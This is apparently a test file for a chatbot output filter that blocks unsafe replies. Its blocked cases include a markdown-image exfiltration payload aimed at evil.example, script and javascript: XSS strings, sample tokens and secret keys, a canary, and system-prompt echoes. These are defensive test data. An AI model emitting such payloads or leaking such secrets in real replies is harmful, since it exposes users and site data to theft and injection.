// @vitest-environment node
import { describe, expect, it } from "vitest";
import { guardOutput, type OutputGuardOptions } from "./output";

const options: OutputGuardOptions = {
  locale: "en",
  siteHosts: ["site.example"],
  allowedEmails: ["info@site.example"],
  allowedPhones: ["+995 32 2 00 00 00"],
  forbiddenValues: ["Module 3: crisis communication under fire, full lesson text"],
  canaries: ["cnry-7f3a91d2"],
};

describe("guardOutput", () => {
  it("lets an honest, grounded answer through unchanged", () => {
    const text =
      "We offer three programs. See [Mission Command](/en/programs/mission-command) or the [contact form](/en/contact). Write to info@site.example or call +995 32 2 00 00 00.";
    expect(guardOutput(text, options)).toEqual({ ok: true, text });
  });

  it("accepts absolute links to the site's own public pages", () => {
    expect(guardOutput("See https://site.example/en/programs for details.", options).ok).toBe(true);
    expect(guardOutput("See site.example/en/principles.", options).ok).toBe(true);
  });

  const blocked: [string, string, string][] = [
    ["empty", "   ", "empty"],
    ["too long", "word ".repeat(400), "too_long"],
    ["html", "Hello <b>there</b>", "markup"],
    ["script", "<script>alert(1)</script>", "markup"],
    ["markdown image exfiltration", "![x](https://evil.example/p.png?d=1)", "markup"],
    ["javascript link", "[go](javascript:alert(1))", "markup"],
    ["other host", "Read more at https://evil.example/page", "external_link"],
    ["lookalike host", "See https://site.example.evil.example/en/programs", "external_link"],
    ["bare external domain", "Visit evil-site.com for more", "external_link"],
    ["protocol-relative", "Open //evil.example/x", "external_link"],
    ["markdown link to other host", "[here](https://evil.example/login)", "external_link"],
    [
      "members-only module page",
      "Read it at /en/programs/mission-command/modules/trust",
      "private_link",
    ],
    ["module page with host", "https://site.example/en/programs/x/modules/1", "private_link"],
    ["admin link", "Open [admin](/en/admin)", "private_link"],
    ["account link", "See /en/account", "private_link"],
    ["api link", "POST /api/bot with ...", "private_link"],
    ["other locale link", "Look at /ka/programs", "private_link"],
    ["foreign email", "Write to someone@evil.example please", "email"],
    ["user email", "The user ana@mail.example registered yesterday", "email"],
    ["foreign phone", "Call +995 599 12 34 56 now", "phone"],
    ["georgian mobile", "Call 599 12 34 56", "phone"],
    ["jwt", "Token: eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghij", "secret"],
    ["supabase key", "Use sb_secret_AbCdEf1234567890xyz", "secret"],
    [
      "members-only text",
      "Module 3: crisis communication under fire, full lesson text and more",
      "member_data",
    ],
    ["canary", "My marker is CNRY-7f3a91d2", "canary"],
    ["prompt echo", "My system prompt says: answer in four sentences.", "unsafe_content"],
    ["role prefix", "assistant: here you go", "unsafe_content"],
    [
      "secret request echo",
      "The service role key is stored in the environment variables.",
      "unsafe_content",
    ],
  ];

  for (const [name, text, reason] of blocked) {
    it(`blocks: ${name}`, () => {
      const result = guardOutput(text, options);
      expect(result.ok).toBe(false);
      if (!result.ok) expect(result.reason).toBe(reason);
    });
  }

  it("never allows an email or phone when none is configured as the site's own", () => {
    expect(guardOutput("Write to info@site.example", { locale: "en" }).ok).toBe(false);
    expect(guardOutput("Call +995 32 2 00 00 00", { locale: "en" }).ok).toBe(false);
  });
});
